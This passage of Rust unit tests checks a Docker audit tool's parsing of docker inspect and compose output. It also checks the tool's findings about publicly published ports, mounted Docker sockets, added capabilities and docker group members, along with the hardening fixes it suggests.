        let out = r#"{"Images":[{"Containers":"0","ID":"sha256:575b","Repository":"sqtest-old","SharedSize":"49.69MB","Size":"69.7MB","Tag":"latest","UniqueSize":"20MB"},{"Containers":"1","ID":"sha256:b0b3","Repository":"sqtest-b","SharedSize":"79.69MB","Size":"79.7MB","Tag":"latest","UniqueSize":"2B"},{"Containers":"2","ID":"sha256:9686","Repository":"nginx","SharedSize":"49.69MB","Size":"49.69MB","Tag":"1.27-alpine","UniqueSize":"0B"}],"Containers":[],"Volumes":[],"BuildCache":[]}"#;
        assert_eq!(unused_image_bytes(out), 20_000_000);
        // Docker 29 (containerd store): 40.96MB freed
        let out = r#"{"Images":[{"Containers":"0","UniqueSize":"40.03MB"},{"Containers":"0","UniqueSize":"15kB"},{"Containers":"1","UniqueSize":"23.69kB"},{"Containers":"0","UniqueSize":"908.6kB"}]}"#;
        assert_eq!(unused_image_bytes(out), 40_953_600);
        // every image in use: nothing to free, whatever `docker system df` says
        assert_eq!(unused_image_bytes(r#"{"Images":[{"Containers":"3","UniqueSize":"1GB"}]}"#), 0);
        // unknown counts or sizes count as in use; bad output frees nothing
        assert_eq!(unused_image_bytes(r#"{"Images":[{"Containers":"N/A","UniqueSize":"1GB"},{"Containers":"0","UniqueSize":"N/A"}]}"#), 0);
        assert_eq!(unused_image_bytes("template parsing error"), 0);
    }

    #[test]
    fn test_parse_docker_size_and_system_df() {
        assert_eq!(parse_docker_size("0B"), Some(0));
        assert_eq!(parse_docker_size("12.5kB"), Some(12_500));
        assert_eq!(parse_docker_size("1.5GB"), Some(1_500_000_000));
        assert_eq!(parse_docker_size("bogus"), None);
        let u = parse_system_df(
            "Images\t4.1GB\t3.5GB (85%)\nContainers\t300MB\t0B (0%)\nLocal Volumes\t1.2GB\t1.2GB (100%)\nBuild Cache\t200MB\t200MB\nbogus line\n",
        );
        assert_eq!(u.total, 5_800_000_000);
        assert_eq!((u.images, u.containers, u.volumes, u.build_cache), (3_500_000_000, 0, 1_200_000_000, 200_000_000));
        // volumes are never part of what sq prunes
        assert_eq!(u.prunable(), 3_700_000_000);
        assert_eq!(u.prunable_parts(), "unused images 3.3G, build cache 190.7M");
        assert_eq!(DockerUsage::default().prunable_parts(), "");
    }

    #[test]
    fn test_log_config_and_merge_keeps_other_keys() {
        assert_eq!(log_config(None), LogConfig { driver: "json-file".into(), max_size: None, max_file: None, compress: false });
        let doc = json!({"live-restore": true, "log-opts": {"labels": "app"}});
        let merged = merge_log_opts(Some(&doc), "50M", "5").unwrap();
        assert_eq!(merged["live-restore"], json!(true));
        assert_eq!(merged["log-opts"], json!({"labels": "app", "max-size": "50m", "max-file": "5"}));
        let cfg = log_config(Some(&merged));
        assert_eq!((cfg.max_size.as_deref(), cfg.max_file.as_deref()), (Some("50m"), Some("5")));
        assert_eq!(merge_log_opts(None, "10M", "3").unwrap(), json!({"log-opts": {"max-size": "10m", "max-file": "3"}}));
        assert!(merge_log_opts(Some(&json!([1])), "10M", "3").is_err());
        assert!(render_json(&merged).ends_with("}\n"));
    }

    /// Trimmed `docker inspect` output (Docker 29): a compose postgres on 0.0.0.0 + ::, a caddy on 80/443,
    /// a stopped job, and a portainer with the socket on 127.0.0.1.
    const INSPECT: &str = r#"[
      {"Id":"6c81e8c2bb0e","Name":"/db","State":{"Running":true,"Status":"running"},"LogPath":"/var/lib/docker/containers/a/a-json.log",
       "HostConfig":{"LogConfig":{"Type":"json-file","Config":{}},"Privileged":false,"NetworkMode":"app_default","PidMode":"",
         "Memory":536870912,"RestartPolicy":{"Name":"unless-stopped"},
         "CapAdd":null,"PortBindings":{"5432/tcp":[{"HostIp":"","HostPort":"5432"}]}},
       "Mounts":[{"Type":"volume","Source":"/var/lib/docker/volumes/pg/_data"}],
       "Config":{"Labels":{"com.docker.compose.project.config_files":"/srv/app/compose.yml","com.docker.compose.service":"postgres"}},
       "NetworkSettings":{"Ports":{"5432/tcp":[{"HostIp":"0.0.0.0","HostPort":"5432"},{"HostIp":"::","HostPort":"5432"}]}}},
      {"Name":"/caddy","State":{"Running":true},"LogPath":"/x/c.log",
       "HostConfig":{"LogConfig":{"Type":"json-file","Config":{"max-size":"10m"}},"Privileged":false,"NetworkMode":"bridge",
         "CapAdd":["NET_ADMIN"],"PortBindings":{"443/tcp":[{"HostIp":"0.0.0.0","HostPort":"443"}],"80/tcp":[{"HostIp":"","HostPort":"80"}]}},
       "Mounts":[],"Config":{"Labels":{}},
       "NetworkSettings":{"Ports":{"443/tcp":[{"HostIp":"0.0.0.0","HostPort":"443"}],"80/tcp":[{"HostIp":"0.0.0.0","HostPort":"80"}],"2019/tcp":null}}},
      {"Name":"/job","State":{"Running":false},"LogPath":"",
       "HostConfig":{"LogConfig":{"Type":"journald","Config":{}},"Privileged":true,"PortBindings":{}},
       "Mounts":[],"Config":{"Labels":null},"NetworkSettings":{"Ports":{}}},
      {"Name":"/portainer","State":{"Running":true},"LogPath":"/x/p.log",
       "HostConfig":{"LogConfig":{"Type":"json-file","Config":{}},"Privileged":false,"NetworkMode":"bridge","CapAdd":["CAP_SYS_ADMIN"],
         "PortBindings":{"9443/tcp":[{"HostIp":"127.0.0.1","HostPort":"9443"}]}},
       "Mounts":[{"Type":"bind","Source":"/var/run/docker.sock","Destination":"/var/run/docker.sock"}],"Config":{},
       "NetworkSettings":{"Ports":{"9443/tcp":[{"HostIp":"127.0.0.1","HostPort":"9443"}]}}}
    ]"#;

    #[test]
    fn test_parse_inspect() {
        let list = parse_inspect(INSPECT);
        assert_eq!(list.len(), 4);
        let (db, caddy, job, portainer) = (&list[0], &list[1], &list[2], &list[3]);
        assert_eq!((db.name.as_str(), db.max_size.as_deref(), db.running), ("db", None, true));
        assert_eq!(
            (db.id.as_str(), db.status.as_str(), db.memory_limit, db.restart.as_str()),
            ("6c81e8c2bb0e", "running", 512 << 20, "unless-stopped")
        );
        assert_eq!((caddy.memory_limit, caddy.restart.as_str()), (0, ""));
        let failed = r#"[{"Name":"/api","Created":"2026-12-14T03:18:40.523541413Z","State":{"Status":"created","Error":"no such file"}}]"#;
        let api = &parse_inspect(failed)[0];
        assert_eq!((api.error.as_str(), api.created), ("no such file", sys::parse_iso_epoch("2026-12-14T03:18:40Z")));
        assert_eq!((db.error.as_str(), db.created), ("", None));
        assert!(unlimited(db) && !unlimited(caddy) && !unlimited(job));
        assert_eq!(db.ports.len(), 2);
        assert_eq!(db.exposed().len(), 1, "0.0.0.0 and :: are one port");
        assert_eq!(db.default_bound, vec![5432]);
        assert_eq!(db.compose, Some(("/srv/app/compose.yml".to_string(), "postgres".to_string())));
        assert_eq!(caddy.ports.iter().map(|p| p.host_port).collect::<Vec<_>>(), vec![80, 443], "sorted; 2019 is not published");
        assert_eq!(caddy.default_bound, vec![80]);
        assert_eq!(caddy.caps, vec!["NET_ADMIN"]);
        assert!(dangerous_caps(caddy).is_empty(), "its own network only: harmless");
        assert!(job.privileged && !job.running && job.ports.is_empty() && job.compose.is_none());
        assert!(portainer.docker_sock && portainer.exposed().is_empty());
        assert_eq!(portainer.caps, vec!["SYS_ADMIN"], "written as CAP_SYS_ADMIN there");
        assert!(parse_inspect("Error: No such object").is_empty());
        assert_eq!(parse_stat_sizes("1024 /x/y.log\n"), vec![("/x/y.log".to_string(), 1024)]);
    }

    #[test]
    fn test_reach_and_services() {
        assert_eq!(reach("0.0.0.0"), Reach::Everyone);
        assert_eq!(reach("::"), Reach::Everyone);
        assert_eq!(reach("*"), Reach::Everyone);
        assert_eq!(reach("127.0.0.1"), Reach::Local);
        assert_eq!(reach("[::1]"), Reach::Local);
        assert_eq!(reach("10.0.0.5"), Reach::Address);
        assert_eq!((reach("100.101.5.9"), reach("fd7a:115c::1")), (Reach::Address, Reach::Address), "Tailscale");
        // F6: a port on the server's own public address is as open as one on every address
        assert_eq!((reach("203.0.113.5"), reach("[2001:db8::5]")), (Reach::Everyone, Reach::Everyone));
        assert_eq!(internal_service(5432, 15432), Some("postgres"));
        assert_eq!((internal_service(7000, 6379), internal_service(0, 6379)), (Some("redis"), Some("redis")));
        assert_eq!((internal_service(80, 6379), internal_service(80, 8086)), (None, None), "a website, whatever its port outside");
        assert_eq!(internal_service(8080, 8080), None);
        assert_eq!(internal_service(2049, 2049), Some("nfs"));
        assert_eq!(
            tcp_hosts(Some(&json!({"hosts": ["unix:///var/run/docker.sock", "tcp://0.0.0.0:2375", "tcp://:2376"]}))),
            vec!["0.0.0.0:2375", "0.0.0.0:2376"]
        );
        assert_eq!(count_docker_user_rules("-N DOCKER-USER\n-A DOCKER-USER -j RETURN\n"), 0, "Docker's default chain filters nothing");
        assert_eq!(
            count_docker_user_rules("-N DOCKER-USER\n-A DOCKER-USER -i eth0 -p tcp --dport 5432 -j DROP\n-A DOCKER-USER -j RETURN\n"),
            1
        );
    }

    #[test]
    fn test_review_exposure() {
        let doc = json!({"log-opts": {"max-size": "10m", "max-file": "3"}});
        let mut s = state(Some(doc.clone()), Some(parse_inspect(INSPECT)));
        s.docker_group = vec!["andy".into(), "bob".into()];
        s.sudo_users = Some(vec!["andy".into()]);
        let f = review(&s);
        let db = f.iter().find(|x| x.message.starts_with("container db publishes")).expect("db finding");
        assert_eq!(db.level, sys::Level::Fail);
        assert_eq!(db.message, "container db publishes 5432/tcp (postgres) to everyone (Docker's ports aren't filtered by ufw)");
        let details = db.details.join("\n");
        assert!(details.contains("/srv/app/compose.yml (service postgres): no ports entry found for 5432"), "{}", details);
        assert!(details.contains("\"127.0.0.1:5432:5432\"") && details.contains("# sq-firewall-exception"), "{}", details);
        // caddy's 80 also follows the default address: `--bind local` would take the website offline, so it isn't offered
        assert_eq!(db.fix, None);
        assert!(f.iter().any(|x| x.level == sys::Level::Info && x.message == "web ports open to everyone: caddy 80 443"));
        assert!(
            f.iter()
                .any(|x| x.level == sys::Level::Info && x.message.starts_with("Docker socket mounted (root on this server): portainer"))
        );
        let caps = f.iter().find(|x| x.key == "capabilities:portainer:SYS_ADMIN").expect("capability finding");
        assert!(caps.level == sys::Level::Warn && caps.message.contains("SYS_ADMIN (mounts disks, changes kernel settings)"));
        assert!(!f.iter().any(|x| x.message.contains("job")), "stopped containers expose nothing");
        let group = f.iter().find(|x| x.key == "docker-group:bob").expect("group finding");
        assert!(group.message.starts_with("bob has no sudo") && group.fix.as_deref().unwrap_or("").contains("gpasswd -d bob docker"));
        // sudoers unread (--no-sudo): nobody is known to lack sudo, so nobody is told to leave the group
        let unknown = DockerState { sudo_users: None, ..s.clone() };
        let f2 = review(&unknown);
        assert!(!f2.iter().any(|x| x.key.starts_with("docker-group:")), "{:#?}", f2);
        assert!(f2.iter().any(|x| x.level == sys::Level::Info && x.message == "docker group (root without a password): andy, bob"));

        // without caddy: still no bind fix for db, a compose service. Its network keeps the address it was created
        // with, so "ip" would not move the port: the compose line is the fix
        let mut no_caddy: Vec<Container> = parse_inspect(INSPECT).into_iter().filter(|c| c.name != "caddy").collect();
        assert!(!no_caddy[0].default_bridge() && no_caddy[0].network == "app_default");
        let f = review(&state(Some(doc.clone()), Some(no_caddy.clone())));
        assert_eq!(f.iter().find(|x| x.message.starts_with("container db publishes")).unwrap().fix, None);
        // a docker run container on the default bridge: there the bind fix works, and covers the log limits too
        no_caddy.push(Container {
            name: "api".into(),
            running: true,
            restart: "always".into(),
            network: "bridge".into(),
            ports: vec![PortBinding { host_ip: "0.0.0.0".into(), host_port: 8080, container_port: 8080, proto: "tcp".into() }],
            default_bound: vec![8080],
            ..Default::default()
        });
        let f = review(&state(Some(doc.clone()), Some(no_caddy.clone())));
        let api = f.iter().find(|x| x.message.starts_with("container api publishes")).unwrap();
        assert_eq!(api.fix.as_deref(), Some(FIX_BIND));
        let fixes = sys::render_findings(&f).join("\n");
        assert!(!fixes.contains("sq linux docker update &&"), "one update command, not two: {}", fixes);
        let no_limits = review(&state(None, Some(no_caddy)));
        assert!(no_limits.iter().all(|x| x.fix.as_deref() != Some(FIX_UPDATE)), "the bind fix covers the log limits too");

        // DOCKER-USER rules: sq can't evaluate them, so a database port is a warning, not a failure
        s.docker_user_rules = Some(2);
        let f = review(&s);
        assert_eq!(f.iter().find(|x| x.message.starts_with("container db publishes")).map(|x| x.level), Some(sys::Level::Warn));
        assert!(f.iter().any(|x| x.message.starts_with("DOCKER-USER has 2 rule(s)")));

        // daemon.json "ip": 127.0.0.1 on a Docker that has no default for networks: said as it is, no fix to offer
        let mut local = doc.clone();
        set_default_bind(&mut local, "local", false);
        assert_eq!(local["ip"], json!("127.0.0.1"));
        s.daemon_json = Some(local.clone());
        s.docker_user_rules = None;
        s.version = Some((20, 10));
        let f = review(&s);
        assert!(f.iter().all(|x| x.fix.as_deref() != Some(FIX_BIND)));
        let note = f.iter().find(|x| x.message.starts_with("docker run -p binds to 127.0.0.1 by default")).expect("scope note");
        assert!(note.level == sys::Level::Info && note.message.contains("Docker 20.10 has no such default for compose projects"));
        // the same file on Docker 24+: "ip" alone never reached compose, and the update can now close that gap
        s.version = Some((27, 3));
        let f = review(&s);
        let gap = f.iter().find(|x| x.message.contains("covers docker run only")).expect("gap warning");
        assert_eq!((gap.level, gap.fix.as_deref()), (sys::Level::Warn, Some(FIX_BIND)));
        assert!(render_show(&s).contains("(docker run only; compose networks: all interfaces)"));
        // both defaults set
        set_default_bind(&mut local, "local", true);
        s.daemon_json = Some(local);
        let f = review(&s);
        assert!(f.iter().any(|x| x.level == sys::Level::Ok && x.message.contains("docker run, and compose networks created since")));
        assert!(f.iter().all(|x| x.fix.as_deref() != Some(FIX_BIND)), "{:?}", f);

        // nothing published publicly, a public Docker API without TLS
        let quiet: Vec<Container> = parse_inspect(INSPECT).into_iter().filter(|c| c.name == "portainer").collect();
        let mut s = state(Some(doc), Some(quiet));
        s.api_tcp = vec!["0.0.0.0:2375".into(), "127.0.0.1:2376".into()];
        let f = review(&s);
        assert!(f.iter().any(|x| x.level == sys::Level::Ok && x.message == "no container publishes a port on all interfaces"));
        assert!(f.iter().any(|x| x.level == sys::Level::Fail && x.message.starts_with("Docker API on tcp://0.0.0.0:2375 without TLS")));
        assert!(f.iter().any(|x| x.level == sys::Level::Info && x.message.contains("tcp://127.0.0.1:2376 (this host only)")));

        let show = render_show(&state(None, Some(parse_inspect(INSPECT))));
        assert!(show.contains("5432 → 5432/tcp") && show.contains("0.0.0.0, ::") && show.contains("(postgres)"));
        assert!(show.contains("all interfaces") && show.contains("portainer (cap_add SYS_ADMIN, docker socket)"));
    }

    const COMPOSE: &str = r#"name: app
services:
  alist:
    image: xhofe/alist
    ports:
      - 5244:5244 # sq-firewall-exception
      - "127.0.0.1:5245:5245"
      - '${WEB_PORT:-8080}:80'   # web ui
      - "[::]:9000-9001:9000-9001/udp"

      - 53
      - target: 3000
        published: "3001"
        host_ip: 0.0.0.0
        protocol: tcp  # sq-firewall-exception
    environment:
      - A=1:2
  "db":
    image: postgres
    ports: ["5432:5432", "6379:6379"]   # cache too
  other:
    image: x
    command: ["ports:", "- 1:1"]
volumes:
  data:
"#;

    #[test]
    fn test_compose_ports() {
        let file = "/srv/app/compose.yml";
        let e = compose_ports(COMPOSE, file, "alist");
        let hosts: Vec<Option<(u16, u16)>> = e.iter().map(|p| p.host).collect();
        assert_eq!(hosts, vec![Some((5244, 5244)), Some((5245, 5245)), Some((8080, 8080)), Some((9000, 9001)), None, Some((3001, 3001))]);
        assert_eq!((e[0].line, e[0].text.as_str(), e[0].exception), (6, "- 5244:5244 # sq-firewall-exception", true));
        assert_eq!((e[1].spec.as_str(), e[1].exception), ("127.0.0.1:5245:5245", false));
        assert_eq!(e.iter().map(|p| p.address.as_str()).collect::<Vec<_>>(), vec!["", "127.0.0.1", "", "::", "", "0.0.0.0"]);
        assert_eq!((e[2].spec.as_str(), e[2].container, e[2].line), ("${WEB_PORT:-8080}:80", Some((80, 80)), 8));
        assert_eq!(e[3].proto, "udp");
        assert_eq!((e[4].container, e[4].line), (Some((53, 53)), 11));
        assert!(e[5].long && e[5].exception && e[5].container == Some((3000, 3000)) && e[5].line == 12, "{:?}", e[5]);
        assert!(e.iter().all(|p| p.file == file));

        let db = compose_ports(COMPOSE, file, "db");
        assert_eq!(db.len(), 2);
        assert!(db.iter().all(|p| p.flow && p.line == 20 && !p.exception));
        assert_eq!((db[1].spec.as_str(), db[1].host), ("6379:6379", Some((6379, 6379))));
        assert!(compose_ports(COMPOSE, file, "other").is_empty());
        assert!(compose_ports(COMPOSE, file, "missing").is_empty());
        assert!(compose_ports("version: '3'\n", file, "alist").is_empty());

        assert_eq!(local_spec("5244:5244"), "127.0.0.1:5244:5244");
        assert_eq!(local_spec("\"0.0.0.0:80:80/udp\""), "127.0.0.1:80:80/udp");
        assert_eq!(local_spec("[::]:80:80"), "127.0.0.1:80:80");
        assert_eq!(local_spec("80"), "127.0.0.1::80");
        assert_eq!(local_spec("${WEB_PORT:-8080}:80"), "127.0.0.1:${WEB_PORT:-8080}:80");
        assert_eq!(local_spec("${IP:-0.0.0.0}:${P:-1}:80"), "127.0.0.1:${P:-1}:80");
        assert_eq!(split_comment(r#"- "a#b" # c"#), (r#"- "a#b" "#, " c"));
        assert_eq!(split_comment("- 80:80#x"), ("- 80:80#x", ""));
        assert!(label_covers("5244, 8080", 8080) && label_covers("all", 1) && label_covers("5244/tcp", 5244));
        assert!(!label_covers("52440", 5244) && !label_covers("", 5244));
    }

    #[test]
    fn test_exception_note() {
        assert_eq!(exception_note(" sq-firewall-exception: client API "), Some("client API".to_string()));
        assert_eq!(exception_note(" sq-firewall-exception"), Some(String::new()));
        assert_eq!(exception_note(" web ui"), None);
        assert_eq!(with_note("5241", "client API"), "5241 (client API)");
        assert_eq!(with_note("5241", ""), "5241");

        let yaml = "services:\n  web:\n    ports:\n      - 5241:5241 # sq-firewall-exception: client API\n      - 8080:80 # sq-firewall-exception\n      - target: 3000\n        published: 3000\n        # set by ops\n        protocol: tcp  # sq-firewall-exception: dashboard\n  api:\n    ports: [\"9000:9000\"] # sq-firewall-exception: flow list\n";
        let e = compose_ports(yaml, "c.yml", "web");
        assert_eq!(
            e.iter().map(|p| (p.exception, p.note.as_str())).collect::<Vec<_>>(),
            vec![(true, "client API"), (true, ""), (true, "dashboard")]
        );
        assert_eq!(compose_ports(yaml, "c.yml", "api")[0].note, "flow list");

        let bind = |port: u16| PortBinding { host_ip: "0.0.0.0".into(), host_port: port, container_port: port, proto: "tcp".into() };
        let web = Container {
            name: "web".into(),
            running: true,
            ports: vec![bind(5241), bind(3000)],
            compose: Some(("c.yml".into(), "web".into())),
            compose_ports: e,
            ..Default::default()
        };
        let x = web.exposure();
        assert_eq!((x[0].note.as_str(), x[1].note.as_str()), ("client API", "dashboard"));
        let f = exposure_findings(std::slice::from_ref(&web), None, BindDefaults::default());
        assert!(
            f.iter().any(|x| x.message == "public on purpose (sq-firewall-exception): web 5241 (client API) 3000 (dashboard)"),
            "{:?}",
            f.iter().map(|x| &x.message).collect::<Vec<_>>()
        );
    }

    #[test]
    fn test_exposure_exceptions() {
        let bind = |port: u16| PortBinding { host_ip: "0.0.0.0".into(), host_port: port, container_port: port, proto: "tcp".into() };
        let mut alist = Container {
            name: "alist".into(),
            running: true,
            ports: vec![bind(5244), bind(5245), PortBinding { container_port: 80, ..bind(8080) }, bind(3001)],
            default_bound: vec![5244, 5245, 8080, 3001],
            compose: Some(("/srv/app/compose.yml".into(), "alist".into())),
            compose_ports: compose_ports(COMPOSE, "/srv/app/compose.yml", "alist"),
            ..Default::default()
        };
        let f = exposure_findings(std::slice::from_ref(&alist), None, BindDefaults::default());
        let warned: Vec<&Finding> = f.iter().filter(|x| x.level == sys::Level::Warn).collect();
        assert_eq!(
            warned.iter().map(|x| x.id("firewall")).collect::<Vec<_>>(),
            vec!["docker:public-port:alist:5245/tcp", "docker:public-port:alist:8080/tcp"],
            "one per port, and one name for both reviews that show it"
        );
        assert_eq!(warned[0].message, "container alist publishes 5245/tcp to everyone (Docker's ports aren't filtered by ufw)");
        let d = warned[0].details.join("\n");
        assert!(d.contains("/srv/app/compose.yml line 7:") && d.contains("- \"127.0.0.1:5245:5245\""), "{}", d);
        assert!(d.contains("the container was created before that"), "the file has 127.0.0.1 already: {}", d);
        let d = warned[1].details.join("\n");
        assert!(d.contains("line 8:") && d.contains("- \"127.0.0.1:${WEB_PORT:-8080}:80\""), "{}", d);
        assert!(d.contains("- '${WEB_PORT:-8080}:80'  # sq-firewall-exception: web ui"), "{}", d);
        assert!(warned.iter().all(|w| w.fix.is_none()), "--bind local would also close 5244 and 3001, which are public on purpose");
        assert!(f.iter().any(|x| x.level == sys::Level::Info && x.message == "public on purpose (sq-firewall-exception): alist 5244 3001"));

        // a long-syntax entry, a port without a compose entry
        alist.compose_ports[5].exception = false;
        alist.ports.push(bind(7000));
        let f = exposure_findings(std::slice::from_ref(&alist), None, BindDefaults::default());
        let details =
            |port: &str| f.iter().find(|x| x.key == format!("public-port:alist:{}/tcp", port)).expect("finding").details.join("\n");
        let d = details("3001");
        assert!(d.contains("line 12:") && d.contains("change its host_ip to  127.0.0.1"), "{}", d);
        assert!(details("7000").contains("no ports entry found for 7000"), "{}", details("7000"));

        // docker run: the label, no compose file
        let mut web = Container { name: "web".into(), running: true, ports: vec![bind(9000), bind(9001)], ..Default::default() };
        let f = exposure_findings(std::slice::from_ref(&web), None, BindDefaults::default());
        let w = f.iter().find(|x| x.level == sys::Level::Warn).unwrap();
        assert_eq!(w.fix.as_deref(), None, "-p with an address: the default bind doesn't apply");
        let d = w.details.join("\n");
        assert!(d.contains("started with docker run (no compose file): 9000/tcp"), "{}", d);
        assert!(d.contains("recreate it with -p 127.0.0.1:9000:9000"), "{}", d);
        assert!(d.contains("--label sq-firewall-exception=9000"), "{}", d);
        assert!(d.contains("named volumes stay, files written inside the container are lost"), "{}", d);
        web.exception_label = Some("9000,9001".into());
        let f = exposure_findings(std::slice::from_ref(&web), None, BindDefaults::default());
        assert!(f.iter().all(|x| x.level < sys::Level::Warn), "{:?}", f);
        web.exception_label = Some("9000".into());
        let f = exposure_findings(&[web], None, BindDefaults::default());
        assert!(f.iter().any(|x| x.message.starts_with("container web publishes 9001/tcp to")));
    }

    #[test]
    fn test_no_firewall_rules_and_loopback_before_docker_28() {
        let bind = |ip: &str, port: u16| PortBinding { host_ip: ip.into(), host_port: port, container_port: port, proto: "tcp".into() };
        let db = Container { name: "db".into(), running: true, ports: vec![bind("0.0.0.0", 5432)], ..Default::default() };
        let cache = Container { name: "cache".into(), running: true, ports: vec![bind("127.0.0.1", 6379)], ..Default::default() };

        // "iptables": false: docker-proxy is a listener like any other, the host firewall decides
        let quiet = started("/usr/bin/dockerd -H fd://");
        assert!(iptables_off(Some(&json!({"iptables": false})), &quiet));
        assert!(iptables_off(None, &started("/usr/bin/dockerd -H fd:// --iptables=false")));
        assert!(!iptables_off(Some(&json!({"iptables": true})), &quiet) && !iptables_off(None, &Dockerd::default()));
        assert!(!iptables_off(None, &started("/usr/bin/dockerd --iptables")), "a bare option means true");
        let mut s = state(Some(json!({"iptables": false})), Some(vec![db.clone()]));
        s.iptables_off = true;
        let f = review(&s);
        assert!(f.iter().any(|x| x.level == sys::Level::Info && x.message.starts_with("Docker writes no firewall rules here")), "{:#?}", f);
        assert!(!f.iter().any(|x| x.message.contains("publishes 5432")), "no exposure verdict: the firewall topic has it");
        assert!(render_show(&s).contains("whom the host firewall lets in"), "{}", render_show(&s));
        s.iptables_off = false;
        assert!(review(&s).iter().any(|x| x.level >= sys::Level::Warn && x.message.contains("5432")));
        assert!(!render_show(&s).contains("whom the host firewall lets in"));

        // the default bind back at every interface: what is private only through the default opens up (with the
        // service a port belongs to); a port published with an address, or one that is public already, is not named
        let follows = Container { default_bound: vec![6379], ..cache.clone() };
        let web = Container {
            name: "web".into(),
            running: true,
            ports: vec![bind("127.0.0.1", 8080)],
            default_bound: vec![8080],
            ..Default::default()
        };
        let stopped = Container { name: "old".into(), running: false, ..follows.clone() };
        let open = Container { default_bound: vec![5432], ..db.clone() };
        assert_eq!(default_private(&[follows, cache.clone(), web, stopped, open]), vec!["cache 6379 (redis)", "web 8080"]);
        assert!(default_private(&[cache.clone(), db.clone()]).is_empty());

        // before Docker 28 a port on 127.0.0.1 was still reachable from the same network segment
        let mut s = state(None, Some(vec![cache]));
        s.version = Some((20, 10));
        let f = review(&s);
        let note = f.iter().find(|x| x.message.starts_with("Docker 20.10: a port bound to 127.0.0.1 (cache)")).unwrap();
        assert_eq!(note.level, sys::Level::Info);
        s.version = Some((28, 0));
        assert!(!review(&s).iter().any(|x| x.message.contains("can still be reached by another machine")));
        s.version = Some((20, 10));
        s.containers = Some(vec![db]);
        assert!(!review(&s).iter().any(|x| x.message.contains("can still be reached by another machine")), "nothing on loopback");
    }

    #[test]
    fn test_public_ports_without_an_address() {
        let bind = |ip: &str, port: u16| PortBinding { host_ip: ip.into(), host_port: port, container_port: 80, proto: "tcp".into() };
        const FILE: &str = "/srv/shop/compose.yml";
        let yaml = "services:\n  site:\n    image: nginx\n    ports:\n      - \"8443:80\" # sq-firewall-exception\n      - 443:80\n      - \"9000:80\"\n";
        let site = Container {
            name: "shop-site-1".into(),
            running: true,
            network: "shop_default".into(),
            ports: vec![bind("0.0.0.0", 443), bind("0.0.0.0", 8443), bind("::", 8443), bind("0.0.0.0", 9000)],
            default_bound: vec![443, 8443, 9000],
            compose: Some((FILE.into(), "site".into())),
            compose_ports: compose_ports(yaml, FILE, "site"),
            ..Default::default()
        };
        assert_eq!(public_specs("8443:80", false), vec!["0.0.0.0:8443:80"]);
        assert_eq!(public_specs("127.0.0.1:8443:80", false), vec!["0.0.0.0:8443:80"]);
        assert_eq!(public_specs("8443:80", true), vec!["0.0.0.0:8443:80", "[::]:8443:80"]);
        assert_eq!(local_spec("8443:80"), "127.0.0.1:8443:80");
        assert_eq!(site.unpinned_public().iter().map(|e| e.binding.host_port).collect::<Vec<_>>(), vec![443, 8443]);
        let unaddressed = |f: &[Finding]| f.iter().filter(|x| x.message.contains("without an address")).count();

        // no default bind: the usual findings only. "ip" alone covers docker run: a compose container isn't touched
        assert_eq!(unaddressed(&exposure_findings(std::slice::from_ref(&site), None, BindDefaults::default())), 0);
        assert_eq!(unaddressed(&exposure_findings(std::slice::from_ref(&site), None, BindDefaults { bridge: true, networks: false })), 0);

        // the default for networks: public now, private once the project's network is created again
        let both = BindDefaults { bridge: true, networks: true };
        let f = exposure_findings(std::slice::from_ref(&site), None, both);
        let w = f.iter().find(|x| x.message.contains("without an address")).expect("unpinned finding");
        assert_eq!(w.level, sys::Level::Warn);
        assert_eq!(
            w.message,
            "container shop-site-1 publishes 443 8443 without an address: public now, but the next time its network is created \
             (docker compose down, then up) it binds to 127.0.0.1 (the default bind) and nobody outside reaches it"
        );
        let d = w.details.join("\n");
        assert!(d.contains("keep it public →") && d.contains(" /srv/shop/compose.yml line 6: - \"0.0.0.0:443:80\"\n"), "{}", d);
        // 8443 is public over IPv6 too: an entry with one address would take that away
        assert!(
            d.contains(
                "/srv/shop/compose.yml line 5: - \"0.0.0.0:8443:80\" # sq-firewall-exception  and  - \"[::]:8443:80\" # sq-firewall-exception"
            ),
            "{}",
            d
        );
        let last = "then in the project's folder: docker compose up -d --no-deps site (volumes stay";
        assert!(w.details.last().is_some_and(|l| l.contains(last)), "{}", d);
        assert!(
            f.iter().any(|x| x.message.starts_with("container shop-site-1 publishes 9000/tcp to everyone")),
            "9000 is the usual warning"
        );

        // a project created after the default: marked public on purpose, yet bound to this host only
        let mut hidden = site.clone();
        hidden.ports = vec![bind("127.0.0.1", 443), bind("127.0.0.1", 8443), bind("127.0.0.1", 9000)];
        assert!(hidden.exposed().is_empty() && hidden.unpinned_public().is_empty());
        let f = exposure_findings(&[hidden], None, both);
        let w = f.iter().find(|x| x.message.contains("marked public on purpose")).expect("hidden finding");
        assert!(
            w.message.starts_with(
                "container shop-site-1 has 8443 marked public on purpose (sq-firewall-exception), but it is bound to 127.0.0.1"
            ),
            "{}",
            w.message
        );
        let d = w.details.join("\n");
        assert!(
            d.contains("publish it →") && d.contains(" /srv/shop/compose.yml line 5: - \"0.0.0.0:8443:80\" # sq-firewall-exception"),
            "{}",
            d
        );

        // docker run on Docker's own bridge follows "ip" at its next start
        let api = Container {
            name: "api".into(),
            running: true,
            network: "bridge".into(),
            ports: vec![bind("0.0.0.0", 80)],
            default_bound: vec![80],
            ..Default::default()
        };
        let f = exposure_findings(std::slice::from_ref(&api), None, BindDefaults { bridge: true, networks: false });
        let w = f.iter().find(|x| x.message.contains("without an address")).expect("docker run finding");
        assert!(w.message.contains("public now, but at its next start it binds to 127.0.0.1"), "{}", w.message);
        assert_eq!(w.details[0], color::gray("keep it public →") + " recreate it with -p 0.0.0.0:80:80");
        assert!(w.details.len() == 2 && w.details[1].contains("named volumes stay, files written inside the container are lost"));

        // what `update --bind local` lists: ports to make private, and ports that need an address to stay public
        let db = Container {
            name: "db".into(),
            running: true,
            network: "bridge".into(),
            ports: vec![PortBinding { host_ip: "0.0.0.0".into(), host_port: 5432, container_port: 5432, proto: "tcp".into() }],
            default_bound: vec![5432],
            ..Default::default()
        };
        let all = [site, api, db];
        assert_eq!(default_published(&all, true), vec!["db 5432"]);
        assert_eq!(default_published(&all, false), vec!["shop-site-1 9000"]);
        assert_eq!(public_unpinned(&all, false), vec!["api 80: recreate it with -p 0.0.0.0:80:80"], "before Docker 24: docker run only");
        let pins = public_unpinned(&all, true);
        assert_eq!(pins.len(), 3, "{:?}", pins);
        assert_eq!(pins[0], "shop-site-1 443: /srv/shop/compose.yml line 6: - \"0.0.0.0:443:80\"");
        // and while such a port exists, the review doesn't suggest --bind local for the database next to it
        let f = exposure_findings(&all, None, BindDefaults::default());
